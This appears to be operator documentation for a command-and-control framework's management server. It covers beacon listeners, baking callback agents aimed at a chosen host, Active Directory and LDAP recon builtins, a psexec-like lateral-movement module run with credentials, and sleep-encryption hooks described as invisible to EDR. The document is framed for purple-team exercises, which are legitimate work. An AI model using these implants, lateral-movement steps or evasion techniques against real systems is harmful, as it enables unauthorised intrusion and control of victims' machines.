---
title: "Management server"
---


The management server (`server/cube_server.py`) is the operator console:
it accepts connections from any number of agents and provides an interactive
CLI to run bytecode on them. Internally it is split by domain (all under
`server/`): `cube_core.py` (agent protocol + shared state),
`cube_console.py` (the console commands), `cube_ctl.py` (the control
socket for remote clients), `cube_beacon.py` (HTTP(S) beacon listeners,
used by `cube_listen.py`), `cube_listen.py` (dynamic listeners),
`cube_commands.py` (listen/bake/db), `cube_db.py` (the sqlite state
store); `cube_server.py` wires them together and stays the entry point.
The same
900-line file-size cap as the rest of the codebase applies (see
`docs/architecture.md`).

## Start

Nothing is preconfigured at startup: the server does not require choosing a
port in advance. The server is **always headless** - there is no local
console; the operator drives it through the control socket with the client:

```sh
python3 server/cube_server.py            # control socket: prints its port
python3 server/cube_client.py -p <port> # operator attaches from anywhere
```

`--ctl PORT` fixes the control-socket port (a free one is chosen and
printed at startup otherwise). Listeners are then opened at runtime with
`listen open ...` (see below). The legacy one-shot form still works
(`--port 9001` opens a TCP listener immediately, same for `--http-port` /
`--tls-port`).

Each connecting agent appears with an incremental id and the platform it
announces (`HELLO linux` / `HELLO windows`).

## Local state database (sqlite)

The server keeps its state in a local sqlite file (`cube_state.db` in the
working directory, or `--db PATH`; `--db off` disables it):

- `agents`: every agent session seen (address, platform, transport, beacon
  identity, first/last seen)
- `jobs`: per-session job history with the captured output (capped per job)
- `listeners`: the open listeners, so a restarted server reopens them
  automatically (`--no-restore` opts out)
- `events`: notable server events

`db` shows the counts; any sqlite3 client reads the file while the server
runs (WAL mode).

## Dynamic listeners

```sh
listen                              # list what is open
listen open tcp 9001                # agents connect over raw TCP
listen open http 8080               # HTTP beacon transport
listen open https 8443              # HTTPS beacons (self-signed cert unless
                                    # cert=<pem> key=<pem> is given)
listen close 9001                   # close and forget from the state db
```

The same listener can be closed and reopened on the fly (the close/rebind
window of a few hundred ms is retried automatically). Open listeners are
remembered in the state database and reopened on the next server start, so
the deployment survives a crash or a restart.

## Deploy a preconfigured agent: bake

`bake` generates an agent for a target with a baked C2 profile; the
artifacts land on the machine that asked (through the client they are
fetched back automatically).

Without `host=`/`port=`/`transport=`, bake targets the listener currently
open: a single open listener is baked in by default (a listener bound on
all interfaces is baked as `127.0.0.1` for self-reachability; pass
`host=` to override). With no listener open, or several of them, bake
shows how to choose instead of guessing:

```sh
bake                                  # bakes the open listener
bake listener=9001                    # several listeners: pick by port
bake linux host=10.0.0.5 port=9001 transport=http poll=900 jitter=200
bake win    host=10.0.0.5 port=9001 transport=https
bake linux format=bc host=10.0.0.5 port=9001     # bytecode only, instant
```

- `format=bc` (with `format=exe`, the default): the configured agent
  bytecode, ready to run under any existing `cuber` runner.
- `format=exe`: a full self-contained `cuber` binary with the agent embedded
  (BCVM_EMBED_PAYLOAD): run it with no arguments and the baked agent starts
  itself. `win`/`win64` cross-compiles through the mingw toolchain.
- options: `host`, `port`, `transport`, `poll`, `jitter`, `link_port`,
  `link_host`, `listener` - all baked into the agent source defaults at
  compile time (same mechanism as `tools/embed_build.sh`).

## The operator client

The server is always headless and the client is the console: same command
language, same sessions, plus local-file plumbing on the operator machine.

```sh
python3 server/cube_server.py --port 9001 --ctl 9000
python3 server/cube_client.py --host <server> --port 9000
```

The client is a thin, dependency-free REPL (readline, history, TAB
completion). Unknown commands are forwarded verbatim, so the full command
set (including `c2`, `ldap`, `vm hooks`, ...) keeps working through it.

What the client adds on top of plain forwarding:

- **Local files**: `runbc`/`bgbc` referencing a file on the operator machine
  are pushed to the server first (`_pushmod` control verb), then dispatched,
  so CUBE sources compiled server-side and `.bc` files both travel. The same
  applies to `upload` (local source), while `download` stages the file
  server-side, pulls it back (`_fetchmod`) and writes it locally.
- **Scripted mode**: `cube_client.py -c "agents" -c "use 1" -c "pwd"`
  runs commands and exits, so the whole client is pipeable/scriptable.

Notes:

- One control connection owns one console session (`use` state, job
  tab): several operators can be attached at once, each with their own
  session, but two sessions following the same agent compete for its
  output stream. The intended use is one operator per agent.
- Colors come from the server's own terminal detection: attached to a
  headless server the client receives plain text and strips ANSI when its
  own stdout is not a terminal.
- The control protocol is line-oriented with SMTP-style framing:
  response lines starting with `.` are escaped as `..`, and every response
  ends with a lone `.` line, so arbitrary command output cannot be confused
  with protocol markers.

## CLI basics

- `help`: list the commands of the current context - the main menu only
  shows the server commands (`agents`, `use`, `listen`, `bake`, `db`, ...);
  the agent commands (`runbc`, `c2`, `dns`, `vm`, ...) are listed and
  TAB-completed once a session is entered with `use` (they stay callable
  anywhere: outside a session they fail with a `use <id>` hint).
- `agents`: list connected agents (the current session is marked `*`)
- `use [id]`: enter an agent session (`use` alone picks the first agent)
- `back`: leave the session
- `jobs`: list the session's jobs (color-coded by state)
- `fg <job_id>`: stream job output until it completes (prints elapsed time,
  and stops instead of hanging if the agent disconnects mid-follow)
- `last`: re-run the previous dispatching command verbatim
- `exit`: quit (EOF / Ctrl-D also quits)

### Console conveniences

- **readline** line editing with persistent history (`~/.cube_history`)
  when stdin is a terminal.
- **An empty line is a no-op** (`last` re-runs the previous command on demand).
- **Unknown commands get a "did you mean" hint** instead of a flat error.
- **Colored output** (agent line, job states, errors), automatically disabled
  when stdout is not a terminal or `NO_COLOR` is set.
- The prompt shows the selected agent and its platform:
  `cube(1·linux)>`.

## Running bytecode

- `runbc <module> [args...]`: send a module and follow its output
- `bgbc <module> [args...]`: send in background (`fg <id>` to follow later)

`<module>` accepts, in resolution order:

1. a file path as given (`.bc`, `.cube`, legacy `.mbc1`)
2. a local path with an implied extension (`sysinfo` -> `./sysinfo.bc`)
3. a bare **wrappers/** name (`runbc sysinfo`, `runbc fs_list /etc`)
4. through the client: names previously pushed by the operator client
   (remote `.cube`/`.bc` files land in the server's push dir)

TAB-completion offers wrapper names and local module paths. Positional
arguments are forwarded to the running module and are readable through
`ARGC` / `ARGV` / `ARGV_INT` (or the CUBE `args.*` pseudo-module).

When a `.cube` path is given, the server compiles it **in-process** into the
job namespace (`--proc-id-base 3000 --helper-base 6000`, globals base 0),
so imported modules are isolated from the agent's own procedure and global
slots (see `docs/agent.md`, `docs/system_procs.md`). Compilation errors are
reported with their source location, for example:

```
cube compilation failed: line 3, col 18: syntax error: invalid syntax
```

so a broken payload is a one-line fix, not a subprocess traceback.

When you send a pre-compiled `.bc`, compile it with the same flags or with
the `wrappers/build.sh` script; the "Gotcha" is proc id collisions with the
agent (documented in `system_procs.md`).

Every job prints a one-line header (`[job 3] sysinfo /etc ...`) and the
foreground commands end with a completion marker including the elapsed
time (`[job 3 done in 0.4s]`).

## Module metadata (`# META`) and help

A module documents itself with `# META` comment lines parsed by the
toolchain (validated: a bad platform slug is a compile-time error):

```
# META name: scm_exec
# META desc: psexec-like SCM service creation lateral movement
# META platform: windows          # any | windows | linux
# META pack: lat                  # pack grouping
# META arg: host required "target host ('local' = test on the pivot SCM)"
# META arg: pass required secret "account password"
# META arg: cleanup "remove service + payload after the run" default=no choices=yes,no
```

Surfaces:

- `tools/cube_lang.py --meta module.cube`: print the rendered help
  (usage line, description, platform, argument table with flags
  `required` / `secret` / `default=` / `choices=`).
- console `help <module>`: same rendering for a wrapper name, a path, or a
  `pack.module` reference.
- the **platform guard**: at dispatch time the console compares the META
  platform with the current agent platform and refuses the mismatch
  (prefix the module name with `!` to force).
- unknown META keys/flags and malformed arg lines are compile-time errors.

## Module packs

`packload <dir>` registers a directory of modules; each module's pack and
name come from its `# META` block (falling back to parent-directory name
and file stem). Registered dirs persist in `~/.cube_packs`.

`install <git-url | path>` goes one step further: it CLONES a module
plugin (the cuber-modules layout: `lib/` + `modules/`, `--depth 1`) into
`~/.cube_modules/<name>`, registers it and refreshes the pack index, so
every `pack.module` is callable and TAB-complete immediately. A local
path is registered in place; an already-cloned plugin is pulled.
Shared libraries resolve from the plugin root too (`lib/` like the
legacy `libs/` name).

```
install https://git.example/cuber-modules.git
install ~/cuber-modules
packs
```

```
packload ~/engagement/modules
packs                  # list: pack (n): mod1 mod2 ...
packs lat              # detail: lat.scm_exec [windows] psexec-like ...
help lat.scm_exec      # full META rendering
runbc lat.scm_exec 10.5.10.10 CORP\\svc_admin 'Passw0rd!' C:\\x\\cuber.exe cxrun.exe yes
```

The pack call resolves the module server-side, compiles the `.cube` source
and ships the bytecode to the agent as a normal job (per-call upload).
Module bytes always travel with the job; a pack is an organization +
ergonomics + guard layer, not a persistent agent-side store.

## Builtins (pwd/cd/ls/upload/download/fs)

These commands compile templates on the fly from:

- `agents/builtins/linux/`
- `agents/builtins/win/`
- `agents/builtins/all/` (shared: runs on both platforms, VM-only or
  runtime-branched)

The template directory is chosen from the agent platform, falling back
to the shared `all/` dir. Templates are
plain CUBE sources with `__PLACEHOLDER__` tokens (e.g. `__PATH__`,
`__DATA_HEX__`).

| command | effect |
|---|---|
| `pwd` | print agent working directory |
| `cd <path>` | change agent working directory |
| `ls [path]` | list a directory on the agent |
| `upload <local> <remote>` | send a local file to the agent |
| `download <remote> <local>` | fetch a file from the agent (via `__BINHEX__` framing) |
| `fs on [root]` / `fs off` | toggle agent filesystem policy at runtime (sets a policy `FSRT` jail when a root is given) |
| `cat <path>` | dump a whole file from the agent |
| `grep <pattern> <path>` | remote file grep (agent-side `RE_MATCH`, zero fork) |
| `id` | agent user identity (uid/gid on Linux, `GetUserNameW` on Windows) |
| `uptime` | uptime and load average (/proc on Linux, `GetTickCount64` on Windows) |
| `netstat` | TCP table (/proc on Linux, `GetExtendedTcpTable` on Windows) |
| `modules` | loaded shared libraries of the agent process |

Paths may be quoted; both `upload` and `download` parse their arguments
with shell-like rules.

## Directory / DNS recon builtins (purple)

Three more templates do directory and DNS reconnaissance with the same
zero-process discipline: the agent never forks, it only opens sockets and
reads APIs/config files, so EDR process-tree telemetry sees nothing.

| command | effect |
|---|---|
| `dns <name> [a\|srv] [server]` | raw UDP DNS query via FFI (A or SRV). The nameserver comes from the OS config unless given. |
| `ad [what] [arg]` | Active Directory recon: `dc` (DsGetDcName), `users`/`groups`/`localgroups`/`shares`/`sessions` (NetApi32), `user <name>`. On Linux: the host's own join inventory (kerberos realm, KDCs, sssd, samba) from plain files. |
| `ldap <base> [<filter>] [host=<h:port>] [bind=<dn>] [pass=<pw>]` | free LDAP search via raw libldap FFI. Anonymous when no bind is given. |
| `vm [stat\|procs\|globals\|mem\|socks\|cfg\|ffi\|hooks\|all]` | live introspection of the agent's own VM (`VM_INTROSPECT` hostcall, zero fork): stack/frame depth, loaded procs, non-nil globals, MEM handles, open sockets, the live config store, resolved FFI symbols, and installed FFI dispatch hooks. Default: `stat`. Debug a beacon that has been up for days, leak-check handles after an exercise. |

Typical purple exercise against a domain:

```
dns _ldap._tcp.dc._msdcs.corp.local srv  # locate the DCs
dns _kerberos._tcp.corp.local srv                                  # KDC service records
ad dc corp.local                                                    # DC + forest + sites
ad users dc01.corp.local                                            # domain account names
ad sessions                                                         # who is connected right now
ldap ou=people,dc=corp,dc=local "(objectClass=inetOrgPerson)" \
    host=dc01.corp.local bind=user@corp pass=...                   # directory sweep
```

An OpenLDAP test server (for exercising `ldap` without a domain) can be
stood up with docker:

```
docker run -d --name cuber-ldap -p 3890:389 \
  --env LDAP_DOMAIN="corp.purple" --env LDAP_ADMIN_PASSWORD="admin123" osixia/openldap
```

`ldap dc=corp,dc=purple host=127.0.0.1:3890 bind=cn=admin,dc=corp,dc=purple pass=admin123`
then lists the seeded tree. The e2e test suite detects this server and
checks the builtin against it.

## Userland hooking from the console (purple)

The engine can redirect its own `ffi.call` targets to bytecode procs at
runtime (`HOOK_INSTALL` hostcall) - the sleep-obfuscation and API-rewrite
patterns, straight from jobs. Ship the hook logic as a payload:

```
runbc hook_sleep_encrypt.cube   # payload hooks Sleep, self-encrypts during waits
vm hooks                        # confirm it is installed (symbol -> proc, depth)
```

Ready-made payloads live in `examples/lang_v1_hook_*.cube` (getpid rewrite,
Sleep self-encryption, CreateRemoteThread deny-and-log). The hook only
affects calls issued from the agent's own VM through the FFI layer - no
LD_PRELOAD, no binary patching, nothing touched on disk. `vm hooks` lists
what is live; the `__orig.<symbol>` alias lets the hook proc chain to the
untouched native function whenever it wants.

## Autocomplete

The CLI provides tab completion for `.bc`/`.cube` paths in `runbc`/`bgbc` and
for local paths in `upload`/`download`. Through the operator client, TAB
completes the same command surface remotely: the client sends the cursor
position to the server (`_comp` control verb), so server-side candidates
(wrapper names, agent ids for `use`, `c2`/`vm`/`ad` arguments, ...) are
offered right next to the local path candidates it computes itself.

## Multiple agents

All agents stay connected simultaneously; `use <id>` switches the console
target. Jobs are queued per agent; output from any session's background jobs
is printed opportunistically while you are in that session.

## Notes

- The console blocks in `fg` until the job reports `DONE`; the agent always
  sends `DONE` (even for failing jobs) so a crashed job never wedges the
  console (see `agent.md`).
- For quick local testing of the whole stack (including file transfers),
  run `python3 tools/test_cube_e2e.py`.
